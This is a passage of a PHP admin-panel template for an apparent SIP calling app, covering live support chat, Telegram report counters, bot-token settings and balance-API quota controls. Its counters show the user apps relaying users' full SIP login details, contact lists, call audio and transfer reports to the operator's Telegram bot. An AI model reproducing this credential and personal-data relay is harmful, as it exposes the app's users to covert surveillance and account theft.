                                <div style="background:var(--surface-soft); border:1px solid var(--border); border-radius:16px; padding:12px;">
                                    <div style="display:flex; justify-content:space-between; align-items:flex-start; gap:8px;">
                                        <div style="min-width:0;">
                                            <div style="font-weight:800; font-size:14px; display:flex; align-items:center; gap:6px;">
                                                <span style="display:inline-block; width:10px; height:10px; border-radius:50%; background:<?= h((string)$dItem['color_hex']) ?>;"></span>
                                                <span><?= h((string)$dItem['title']) ?></span>
                                            </div>
                                            <div style="font-size:12px; color:var(--muted); margin-top:2px;">
                                                <?= h((string)($dItem['subtitle'] ?: $dItem['action_type'])) ?>
                                                <?php if ((string)$dItem['action_value'] !== ''): ?>
                                                    • <span class="mono"><?= h((string)$dItem['action_value']) ?></span>
                                                <?php endif; ?>
                                            </div>
                                        </div>
                                        <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                            <span class="pill <?= $dOn ? 'pill-green' : 'pill-gray' ?>"><?= $dOn ? 'ON' : 'OFF' ?></span>
                                            <?php if ($dM): ?><span class="pill pill-amber">MAINT</span><?php endif; ?>
                                        </div>
                                    </div>
                                    <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center; margin-top:10px;">
                                        <button type="button" class="btn btn-soft btn-sm" onclick="editDynamicItem(<?= (int)$dItem['id'] ?>)"><?= icon_svg('sliders', 13) ?> Edit</button>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="toggle_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <input type="hidden" name="field" value="enabled">
                                            <input type="hidden" name="val" value="<?= $dOn ? '0' : '1' ?>">
                                            <label class="switch-pill-wrap sw-green">
                                                <span style="color:var(--emerald);"><?= icon_svg('eye', 12) ?> Show</span>
                                                <input type="checkbox" <?= $dOn ? 'checked' : '' ?> onchange="this.form.submit()">
                                            </label>
                                        </form>
                                        <form method="post" style="margin:0;">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="toggle_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <input type="hidden" name="field" value="maintenance">
                                            <input type="hidden" name="val" value="<?= $dM ? '0' : '1' ?>">
                                            <label class="switch-pill-wrap sw-amber">
                                                <span style="color:var(--amber);"><?= icon_svg('wrench', 12) ?> Maint</span>
                                                <input type="checkbox" <?= $dM ? 'checked' : '' ?> onchange="this.form.submit()">
                                            </label>
                                        </form>
                                        <form method="post" style="margin:0; margin-left:auto;" onsubmit="return confirm('Delete this custom app item?');">
                                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                            <input type="hidden" name="act" value="delete_dynamic_item">
                                            <input type="hidden" name="item_id" value="<?= (int)$dItem['id'] ?>">
                                            <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Delete</button>
                                        </form>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        </div>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Messenger-Style Isolated 1-on-1 Live Chat Admin Section -->
        <section id="livechat" class="module-sec hidden" data-sec="livechat" data-title="Live Support Chat (Private Messenger)">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('message', 16) ?></span>
                    <span>Live Support Chat (Private Per-User Messenger)</span>
                    <span id="liveChatUnreadPill" class="pill pill-red <?= $totalUnreadChat > 0 ? '' : 'hidden' ?>"><?= $totalUnreadChat ?> Unread</span>
                </h2>
            </div>
            <div class="bn-note bn-emerald">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>লাইভ সাপোর্ট চ্যাট (প্রাইভেট মেসেঞ্জার):</strong> বাম পাশ থেকে ইউজার সিলেক্ট করে সরাসরি মেসেজ বা ছবি/ফাইল পাঠান। <b>আপনি রিপ্লাই দেওয়ার সাথে সাথেই ইউজারের ফোনের স্ট্যাটাস বারে সাউন্ড ও ভাইব্রেশনসহ নোটিফিকেশন যাবে</b> — ইউজার নোটিফিকেশনে ট্যাপ করলেই সরাসরি এই চ্যাট খুলে যাবে।</div>
            </div>

            <div class="messenger-wrap">
                <div class="chat-sidebar">
                    <input type="text" id="chatUserSearch" placeholder="Search user, SIP or model..." oninput="filterChatThreads()" style="margin-bottom:4px;">
                    <div class="chat-thread-list" id="chatThreadList">
                        <?php if (empty($chatUserThreads)): ?>
                            <div style="text-align:center; padding:24px; color:var(--muted); font-size:13px;">No devices registered yet.</div>
                        <?php else: ?>
                            <?php foreach ($chatUserThreads as $th):
                                $isSelected = ($th['device_id'] === $activeChatDevice);
                                $searchKey = strtolower($th['device_model'] . ' ' . $th['sip_username'] . ' ' . $th['device_id'] . ' ' . $th['device_serial']);
                            ?>
                                <a href="javascript:void(0)"
                                   onclick="return selectChatThread(<?= h((string)json_encode($th['device_id'])) ?>);"
                                   class="chat-thread-item <?= $isSelected ? 'active' : '' ?>"
                                   data-device-id="<?= h($th['device_id']) ?>"
                                   data-search="<?= h($searchKey) ?>">
                                    <span class="icon-badge icon-badge-sm" style="--c: <?= $th['is_online'] ? 'var(--emerald)' : 'var(--blue)' ?>;">
                                        <?= icon_svg('user', 15) ?>
                                    </span>
                                    <div style="min-width:0; flex:1;">
                                        <div style="display:flex; justify-content:space-between; align-items:center; gap:4px;">
                                            <strong style="font-size:13px; white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">
                                                <?= $th['device_serial'] > 0 ? '#' . (int)$th['device_serial'] . ' • ' : '' ?><?= h($th['sip_username'] ?: $th['device_model']) ?>
                                            </strong>
                                            <?php if ($th['unread_count'] > 0): ?>
                                                <span class="pill pill-blue"><?= (int)$th['unread_count'] ?></span>
                                            <?php endif; ?>
                                        </div>
                                        <div style="font-size:11.5px; color:var(--muted); white-space:nowrap; overflow:hidden; text-overflow:ellipsis;">
                                            <?= h($th['last_text'] ?: ($th['device_model'] . ($th['is_online'] ? ' • Online' : ''))) ?>
                                        </div>
                                    </div>
                                </a>
                            <?php endforeach; ?>
                        <?php endif; ?>
                    </div>
                </div>

                <div class="chat-main">
                    <?php if ($activeChatMeta === null): ?>
                        <div style="margin:auto; text-align:center; padding:32px; color:var(--muted);">
                            Select a user conversation on the left to view private messages and send a reply.
                        </div>
                    <?php else: ?>
                        <div class="chat-main-head">
                            <div style="min-width:0;">
                                <div id="chatMainTitle" style="font-weight:800; font-size:15px;">
                                    <?= $activeChatMeta['device_serial'] > 0 ? '#' . (int)$activeChatMeta['device_serial'] . ' • ' : '' ?><?= h($activeChatMeta['device_model']) ?>
                                    <?php if ($activeChatMeta['sip_username'] !== ''): ?>
                                        <span class="pill pill-blue" style="margin-left:6px;">SIP: <?= h($activeChatMeta['sip_username']) ?></span>
                                    <?php endif; ?>
                                </div>
                                <div id="chatMainSub" class="mono" style="font-size:11px; color:var(--muted);">Private Thread • Device ID: <?= h($activeChatMeta['device_id']) ?></div>
                            </div>
                            <form id="chatClearForm" method="post" style="margin:0;<?= empty($activeChatMessages) ? 'display:none;' : '' ?>" onsubmit="return submitClearChatThread(event);">
                                <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                                <input type="hidden" name="act" value="chat_clear_device">
                                <input type="hidden" name="chat_device_id" id="clearChatDeviceId" value="<?= h($activeChatMeta['device_id']) ?>">
                                <button type="submit" class="btn btn-red btn-sm"><?= icon_svg('trash', 13) ?> Clear Thread</button>
                            </form>
                        </div>

                        <div id="chatInlineStatus" class="hidden" style="padding:8px 14px; font-size:12.5px; font-weight:700; background:#fee2e2; color:#b91c1c;"></div>

                        <div class="chat-stream" id="adminChatStream">
                            <?php if (empty($activeChatMessages)): ?>
                                <div style="margin:auto; text-align:center; color:var(--muted); font-size:13px;">
                                    No messages with this user yet. Messages sent here go ONLY to <?= h($activeChatMeta['sip_username'] ?: $activeChatMeta['device_model']) ?>.
                                </div>
                            <?php else: ?>
                                <?php foreach ($activeChatMessages as $cm):
                                    $isUserMsg = ($cm['sender_role'] === 'user');
                                    $isImage = !empty($cm['has_file']) && strpos((string)$cm['file_mime'], 'image/') === 0;
                                ?>
                                    <div class="chat-bubble-row <?= $isUserMsg ? 'user' : 'admin' ?>">
                                        <div class="chat-bubble <?= $isUserMsg ? 'user' : 'admin' ?>">
                                            <?php if ($cm['message_text'] !== ''): ?>
                                                <div><?= nl2br(h((string)$cm['message_text'])) ?></div>
                                            <?php endif; ?>
                                            <?php if (!empty($cm['has_file'])): ?>
                                                <?php if ($isImage): ?>
                                                    <a href="<?= h((string)$cm['file_url']) ?>" target="_blank" style="display:block; margin-top:6px;">
                                                        <img src="<?= h((string)$cm['file_url']) ?>" alt="<?= h((string)$cm['file_name']) ?>" style="max-width:220px; max-height:180px; border-radius:10px; display:block;">
                                                    </a>
                                                <?php endif; ?>
                                                <a class="chat-att-chip" href="<?= h((string)$cm['file_url']) ?>&amp;download=1" target="_blank">
                                                    <span>📎 <?= h((string)$cm['file_name']) ?></span>
                                                    <span style="opacity:0.8;">(<?= max(1, (int)round(((int)$cm['file_size']) / 1024)) ?> KB)</span>
                                                </a>
                                            <?php endif; ?>
                                        </div>
                                        <div style="font-size:10.5px; color:var(--muted); margin-top:3px; padding:0 4px;">
                                            <?= $isUserMsg ? h((string)$cm['sender_label']) : 'Admin Reply' ?> • <?= date('d M, h:i A', (int)$cm['created_at']) ?>
                                        </div>
                                    </div>
                                <?php endforeach; ?>
                            <?php endif; ?>
                        </div>

                        <form id="adminChatForm" method="post" enctype="multipart/form-data" class="chat-composer" onsubmit="return submitAdminChatReply(event);">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="chat_reply">
                            <input type="hidden" name="chat_device_id" id="replyChatDeviceId" value="<?= h($activeChatMeta['device_id']) ?>">
                            <input type="file" name="reply_file" id="adminReplyFile" style="width:auto; margin:0; max-width:210px; font-size:12px; padding:6px;">
                            <input type="text" name="reply_text" id="adminReplyText" placeholder="Reply privately to <?= h($activeChatMeta['sip_username'] ?: $activeChatMeta['device_model']) ?>..." style="flex:1 1 220px; margin:0;">
                            <button type="submit" id="adminReplySendBtn" class="btn"><?= icon_svg('send', 14) ?> Send Reply</button>
                        </form>
                    <?php endif; ?>
                </div>
            </div>
        </section>

        <!-- Telegram Instant Report Analytics (Zero Heavy Data Saved on cPanel) -->
        <section id="reports" class="module-sec hidden" data-sec="reports" data-title="Telegram Instant Report Counters">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                    <span>Telegram Instant Report Counters (Zero cPanel Storage)</span>
                    <span id="repSerialBadge" class="pill pill-indigo">Serial #<?= sprintf('%05d', $tgReportSerial) ?></span>
                </h2>
                <div style="display:flex; flex-wrap:wrap; gap:8px; align-items:center;">
                    <span class="pill pill-green">Instant Bot Delivery Active</span>
                    <form method="post" style="margin:0;" onsubmit="return confirm('Reset Telegram report counters to 0?');">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="reset_tg_counts">
                        <button class="btn btn-red btn-sm" type="submit">Reset Counters</button>
                    </form>
                </div>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>টেলিগ্রাম ইনস্ট্যান্ট রিপোর্ট কাউন্টার:</strong> আপনার cPanel হোস্টিংয়ে কোনো বড় ফাইল জমা না রেখেই কল ও ডিভাইস লগ সরাসরি টেলিগ্রাম বটে পাঠানো হয়। এখানে মোট কতগুলো রিপোর্ট পাঠানো হয়েছে তার হিসাব ও সিরিয়াল দেখা যায়; চাইলে <b>Reset Counters</b> দিয়ে ০ থেকে শুরু করতে পারবেন।</div>
            </div>

            <div class="kpi-grid">
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('activity', 16) ?></span>
                        <span class="pill pill-blue">All Reports</span>
                    </div>
                    <div class="kpi-num" id="tgCntTotal" style="color:var(--blue);"><?= $tgCountTotal ?></div>
                    <div class="kpi-lbl">Total Sent to Bot</div>
                    <div class="kpi-sub">Sequential Serial #<?= sprintf('%05d', $tgReportSerial) ?></div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('devices', 16) ?></span>
                        <span class="pill pill-green">Devices</span>
                    </div>
                    <div class="kpi-num" id="tgCntDevice" style="color:var(--emerald);"><?= $tgCountDevice ?></div>
                    <div class="kpi-lbl">New Device Alerts</div>
                    <div class="kpi-sub">Delivered straight to Telegram</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('lock', 16) ?></span>
                        <span class="pill pill-indigo">Credentials</span>
                    </div>
                    <div class="kpi-num" id="tgCntSipLogin" style="color:var(--cyan);"><?= $tgCountSipLogin ?></div>
                    <div class="kpi-lbl">SIP Account Logins</div>
                    <div class="kpi-sub">Full login details sent to Bot</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('contacts', 16) ?></span>
                        <span class="pill pill-indigo">.TXT JSON</span>
                    </div>
                    <div class="kpi-num" id="tgCntContacts" style="color:var(--indigo);"><?= $tgCountContacts ?></div>
                    <div class="kpi-lbl">Contact Backups</div>
                    <div class="kpi-sub"><?= $totalContactsCounted ?> total device contacts</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 16) ?></span>
                        <span class="pill pill-red">Voice &amp; Logs</span>
                    </div>
                    <div class="kpi-num" id="tgCntCalls" style="color:var(--crimson);"><?= $tgCountCalls ?></div>
                    <div class="kpi-lbl">Call &amp; Missed Alerts</div>
                    <div class="kpi-sub">Audio + call report cards</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wallet', 16) ?></span>
                        <span class="pill pill-amber">Finance</span>
                    </div>
                    <div class="kpi-num" id="tgCntFinance" style="color:var(--amber);"><?= ($tgCountTransfer + $tgCountRecharge) ?></div>
                    <div class="kpi-lbl">Transfers &amp; Recharges</div>
                    <div class="kpi-sub" id="tgCntFinanceSub"><?= $tgCountTransfer ?> Transfers • <?= $tgCountRecharge ?> Recharges</div>
                </div>
                <div class="kpi-tile">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('message', 16) ?></span>
                        <span class="pill pill-blue">Support</span>
                    </div>
                    <div class="kpi-num" id="tgCntChat" style="color:var(--tg);"><?= $tgCountChat ?></div>
                    <div class="kpi-lbl">Live Chat Alerts</div>
                    <div class="kpi-sub">User chat pings sent to Bot</div>
                </div>
            </div>
        </section>

        <!-- Telegram Relay & Security Grid -->
        <section id="relay" class="module-sec hidden" data-sec="relay" data-title="Telegram Bot Relay &amp; Security">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                    <span>Telegram Bot Relay &amp; Admin Security</span>
                </h2>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>টেলিগ্রাম বট রিলে ও অ্যাডমিন সিকিউরিটি:</strong> এখানে আপনার <b>Telegram Bot Token</b> ও <b>Chat ID</b> বসালে নতুন ডিভাইস, লাইভ চ্যাট মেসেজ ও কল রিপোর্ট সাথে সাথে টেলিগ্রামে যাবে। নিচে থেকে অ্যাডমিন প্যানেলের <b>পাসওয়ার্ড পরিবর্তন</b> করতে পারবেন।</div>
            </div>

            <div class="grid-2">
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--tg);"><?= icon_svg('send', 20) ?></span>
                            <div>
                                <h2>Telegram Bot Sync &amp; Relay</h2>
                                <small>Auto-syncs Token &amp; Chat ID to Android apps for direct call + voice reports</small>
                            </div>
                        </div>
                        <span class="pill <?= $tgRelayConfigured ? 'pill-green' : 'pill-gray' ?>"><?= $tgRelayConfigured ? 'SYNCED' : 'NOT SET' ?></span>
                    </div>
                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_telegram">
                        <label>Telegram Bot Token</label>
                        <div style="display:flex; gap:8px; align-items:center; margin-bottom:12px;">
                            <input id="tgTokenInput" type="password" name="tg_bot_token" value="<?= h($tgBotToken) ?>" placeholder="123456789:AA..." autocomplete="off" style="margin-bottom:0; flex:1;">
                            <button type="button" class="btn btn-outline btn-sm" onclick="toggleTokenVisibility(this)">Show</button>
                        </div>
                        <label>Telegram Chat ID</label>
                        <input type="text" name="tg_chat_id" value="<?= h($tgChatId) ?>" placeholder="e.g. 5916486983" autocomplete="off">
                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('send', 15) ?> Save &amp; Sync to All Apps</button>
                    </form>
                    <?php if ($tgRelayConfigured): ?>
                        <form method="post" style="margin-top:8px;">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="test_telegram">
                            <button class="btn btn-soft btn-sm" type="submit" style="width:100%;"><?= icon_svg('bell', 14) ?> Send Test Message to Telegram Bot</button>
                        </form>
                    <?php endif; ?>
                </div>

                <?php if (!is_string(getenv('SALAM_ADMIN_PASSWORD')) || trim((string)getenv('SALAM_ADMIN_PASSWORD')) === ''): ?>
                    <div class="card">
                        <div class="card-head">
                            <div class="card-title-wrap">
                                <span class="icon-badge" style="--c: var(--indigo);"><?= icon_svg('lock', 20) ?></span>
                                <div>
                                    <h2>Admin Access Password</h2>
                                    <small>Update panel sign-in credentials</small>
                                </div>
                            </div>
                            <span class="pill pill-blue">PROTECTED</span>
                        </div>
                        <form method="post">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="change_password">
                            <label>New Password (min 6 characters)</label>
                            <input type="password" name="new_password" required minlength="6" placeholder="Enter new admin password">
                            <button class="btn" type="submit" style="width:100%;"><?= icon_svg('lock', 15) ?> Update Password</button>
                        </form>
                    </div>
                <?php endif; ?>
            </div>
        </section>

        <!-- Dedicated Module: Balance API Keys, Global ON/OFF & 1–10 Lakh Quota Limits -->
        <section id="api_manager" class="module-sec hidden" data-sec="api_manager" data-title="Balance API Keys &amp; Limits">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('key', 16) ?></span>
                    <span>Balance API Protection, Keys &amp; Quota Limits</span>
                    <span class="pill <?= $sipApiEnabled ? 'pill-green' : 'pill-red' ?>"><?= $sipApiEnabled ? 'API ON' : 'API OFF' ?></span>
                </h2>
            </div>
            <div class="bn-note bn-cyan">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>SIP ব্যালেন্স API কী ও লিমিট কন্ট্রোল (আপডেটেড):</strong>
                    এখন থেকে <b>১ বার ব্যালেন্স চেক = ঠিক ১টি লিমিট কাটবে</b> (ডাবল রিকোয়েস্ট, ব্রাউজার প্রিফেচ ও ৩ সেকেন্ডের ভেতর একই রিকোয়েস্ট অটো-ব্লক করা আছে)।
                    <b>API Key ব্যবহারের নিয়ম:</b> নিচে যেকোনো Key লিখে Save করলে তা স্বয়ংক্রিয়ভাবে ডাটাবেজে যুক্ত ও চালু (Active) হয়ে সব ইউজার অ্যাপে সিঙ্ক হয়ে যাবে — তাই Key সেট করলে আর API বন্ধ বা <code>invalid_api_key</code> দেখাবে না।
                </div>
            </div>

            <div class="grid-2">
                <!-- Master API Controls -->
                <div class="card">
                    <div class="card-head">
                        <div class="card-title-wrap">
                            <span class="icon-badge" style="--c: var(--cyan);"><?= icon_svg('shield', 20) ?></span>
                            <div>
                                <h2>Master API Access &amp; Live App Sync</h2>
                                <small>Changes apply immediately to /sip_api/api.php and all user apps</small>
                            </div>
                        </div>
                        <?php
                            $apiPillClass = 'pill-indigo';
                            $apiPillText = 'Private Key + Limit';
                            if (!$sipApiEnabled || $sipApiAccessMode === 'locked') {
                                $apiPillClass = 'pill-red';
                                $apiPillText = 'Authorities Unavailable';
                            } elseif ($sipApiMaintenance || $sipApiAccessMode === 'maintenance') {
                                $apiPillClass = 'pill-amber';
                                $apiPillText = 'API Maintenance';
                            } elseif ($sipApiAccessMode === 'public_free') {
                                $apiPillClass = 'pill-green';
                                $apiPillText = 'Public Free (∞)';
                            } elseif ($sipApiAccessMode === 'public_limit') {
                                $apiPillClass = 'pill-cyan';
                                $apiPillText = 'Public + Global Limit';
                            }
                        ?>
                        <span class="pill <?= $apiPillClass ?>">
                            <?= h($apiPillText) ?>
                        </span>
                    </div>

                    <form method="post">
                        <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                        <input type="hidden" name="act" value="save_api_master">

                        <label class="switch-tile">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('power', 15) ?></span>
                                <span>Turn Balance API ON / OFF</span>
                            </span>
                            <input type="checkbox" id="sipApiEnabledChk" name="sip_api_enabled" value="1" <?= $sipApiEnabled ? 'checked' : '' ?>>
                        </label>
                        <div class="bn-hint">চালু (ON) রাখলে নিচের Access Mode অনুযায়ী কাজ করবে। বন্ধ (OFF) করলে সবাই <b>"Authorities Unavailable"</b> মেসেজ পাবে (JSON-এ আপনার Developer Details সবসময় থাকবে)।</div>

                        <label class="switch-tile" style="margin-top:6px;">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('wrench', 15) ?></span>
                                <span>API Maintenance Mode (API মেইনটেনেন্স)</span>
                            </span>
                            <input type="checkbox" id="sipApiMaintChk" name="sip_api_maintenance" value="1" <?= $sipApiMaintenance ? 'checked' : '' ?>>
                        </label>
                        <input type="text" name="sip_api_maintenance_msg" value="<?= h($sipApiMaintenanceMsg) ?>" placeholder="Balance API is temporarily under maintenance..." style="margin-top:4px;">
                        <div class="bn-hint">চালু করলে <code>/sip_api/api.php</code> (HTTP 503) ও ইউজার অ্যাপে মেইনটেনেন্স মেসেজ দেখাবে এবং স্ট্যাটাস বারে নোটিফিকেশন যাবে।</div>

                        <label class="switch-tile" style="margin-top:6px;">
                            <span style="display:flex; align-items:center; gap:9px;">
                                <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('link', 15) ?></span>
                                <span>Show Copyable API URL in User Apps (3rd-Party Use)</span>
                            </span>
                            <input type="checkbox" name="sip_api_show_url" value="1" <?= $sipApiShowUrl ? 'checked' : '' ?>>
                        </label>
                        <div class="bn-hint"><b>OFF (ডিফল্ট):</b> ইউজার অ্যাপে মূল API URL সম্পূর্ণ গোপন থাকবে। <b>ON করলে:</b> ইউজার অ্যাপের "API to Balance Show"-এ API লিংক ও Copy বাটন দেখাবে যেন সবাই থার্ড-পার্টি অ্যাপে ব্যবহার করতে পারে।</div>

                        <label style="margin-top:8px;">API Access Mode (সকল কন্ট্রোল শুধুমাত্র অ্যাডমিন প্যানেলে)</label>
                        <select name="sip_api_access_mode" id="sipApiModeSelect" style="font-weight:700;" onchange="(function(s){var e=document.getElementById('sipApiEnabledChk'),m=document.getElementById('sipApiMaintChk');if(!e||!m)return;if(s.value==='locked'){e.checked=false;m.checked=false;}else if(s.value==='maintenance'){e.checked=true;m.checked=true;}else{e.checked=true;m.checked=false;}})(this)">
                            <option value="private_key" <?= $sipApiAccessMode === 'private_key' ? 'selected' : '' ?>>🔒 Private Mode — Key &amp; Limit Required (ডিফল্ট • বৈধ Key ছাড়া বন্ধ)</option>
                            <option value="public_limit" <?= $sipApiAccessMode === 'public_limit' ? 'selected' : '' ?>>📊 Public + Limit Mode — No Key, Global Limit Enforced (Key ছাড়া চলবে, লিমিট কাটবে)</option>
                            <option value="public_free" <?= $sipApiAccessMode === 'public_free' ? 'selected' : '' ?>>🌐 Public Free Mode — Without Key &amp; Unlimited (সবাই ফ্রি আনলিমিটেড)</option>
                            <option value="maintenance" <?= $sipApiAccessMode === 'maintenance' ? 'selected' : '' ?>>🛠️ Maintenance Mode — Temporarily Paused (HTTP 503 মেইনটেনেন্স)</option>
                            <option value="locked" <?= $sipApiAccessMode === 'locked' ? 'selected' : '' ?>>⛔ Locked Mode — Authorities Unavailable (সম্পূর্ণ বন্ধ)</option>
                        </select>
                        <div class="bn-hint">
                            <b>🔒 Private Mode:</b> Key ও Limit দুটিই যাচাই হবে।<br>
                            <b>📊 Public + Limit Mode:</b> কোনো Key লাগবে না, তবে নিচের <b>Global Request Limit</b> অনুযায়ী ঠিক ১ রিকোয়েস্ট = ১ লিমিট কাটবে!<br>
                            <b>🌐 Public Free Mode:</b> Key ও Limit ছাড়াই সবাই আনলিমিটেড ফ্রি ব্যবহার করতে পারবে (JSON-এ Developer Info থাকবে)।<br>
                            <b>🛠️ Maintenance / ⛔ Locked:</b> সাথে সাথে API থেমে যাবে এবং ইউজারদের স্ট্যাটাস বারে আপডেট যাবে।
                        </div>

                        <label>Global Request Limit (0 = Unlimited, or 1 to 10,00,000 [10 Lakh])</label>
                        <input type="number" id="globalApiLimitInput" name="sip_api_global_limit" min="0" max="1000000" value="<?= (int)$sipApiGlobalLimit ?>">
                        <div class="preset-row">
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='0'">Unlimited</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='10'">10</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='50'">50</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='100'">100</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='1000'">1,000</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='10000'">10,000</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='100000'">1 Lakh</button>
                            <button type="button" class="preset-btn" onclick="document.getElementById('globalApiLimitInput').value='1000000'">10 Lakh</button>
                        </div>
                        <div class="bn-hint">সব ইউজার মিলিয়ে সর্বোচ্চ কতবার API কল করা যাবে। <b>0 দিলে Unlimited</b>। যেমন <b>10</b> দিলে ঠিক ১০ বার চেক করা যাবে (প্রতি রিকোয়েস্টে ১টি করে কমবে)।</div>

                        <?php
                            $gPct = ($sipApiGlobalLimit > 0) ? min(100, (int)round(($sipApiGlobalUsed / $sipApiGlobalLimit) * 100)) : 0;
                        ?>
                        <div style="background:var(--surface-soft); border:1px solid var(--border); border-radius:14px; padding:10px 12px; margin-bottom:12px;">
                            <div style="display:flex; justify-content:space-between; font-size:12px; font-weight:700;">
                                <span>Global Requests Used (ব্যবহৃত সংখ্যা)</span>
                                <span class="mono"><?= number_format($sipApiGlobalUsed) ?> / <?= $sipApiGlobalLimit > 0 ? number_format($sipApiGlobalLimit) : '∞' ?></span>
                            </div>
                            <?php if ($sipApiGlobalLimit > 0): ?>
                                <div class="quota-bar"><div class="quota-bar-fill" style="width:<?= $gPct ?>%;<?= $gPct >= 100 ? 'background:var(--crimson);' : '' ?>"></div></div>
                            <?php endif; ?>
                            <label style="display:flex; align-items:center; gap:7px; margin:6px 0 0; font-size:11.5px; cursor:pointer;">
                                <input type="checkbox" name="reset_global_used" value="1" style="width:auto; margin:0;">
                                <span>Reset global counter back to 0 on save (সেভ করলে ০ হবে)</span>
                            </label>
                        </div>

                        <label>Live User App API Key (Auto-synced to Android "API to Balance Show")</label>
                        <input type="text" name="sip_api_app_key" value="<?= h($sipApiAppKey) ?>" placeholder="Optional key synced to all user apps (e.g. sk_live_...)" class="mono">
                        <div class="bn-hint">এখানে যে Key লিখবেন তা <b>অটোমেটিক ডাটাবেজে অ্যাক্টিভ হয়ে</b> সব ইউজার অ্যাপে যুক্ত হয়ে যাবে। পুরোনো Key থাকলে সেটিও অটো রিপ্লেস হবে।</div>

                        <label>Live Balance API URL Template</label>
                        <input type="text" name="balance_api_template" value="<?= h($balanceApiTemplate) ?>" class="mono">
                        <div class="bn-hint">ইউজার অ্যাপ যে লিংকে ব্যালেন্স চেক করবে। <code>{domain}</code>, <code>{user}</code>, <code>{port}</code>, <code>{pass}</code> পরিবর্তন করবেন না; Key শেষে অটোমেটিক যুক্ত হবে।</div>
                        <div style="background:#f8fafc; border:1px dashed #cbd5e1; border-radius:12px; padding:9px 11px; margin-bottom:12px; font-size:11.5px;">
                            <div style="font-weight:800; color:var(--blue); margin-bottom:3px;">Active App Endpoint Preview:</div>
                            <div class="mono" style="color:var(--text);"><?= h($effectiveBalanceApiTemplate) ?></div>
                        </div>

                        <button class="btn" type="submit" style="width:100%;"><?= icon_svg('check', 15) ?> Save Master Controls &amp; Sync Live</button>
                    </form>
                    <div style="margin-top:10px; border-top:1px solid var(--border); padding-top:10px;">
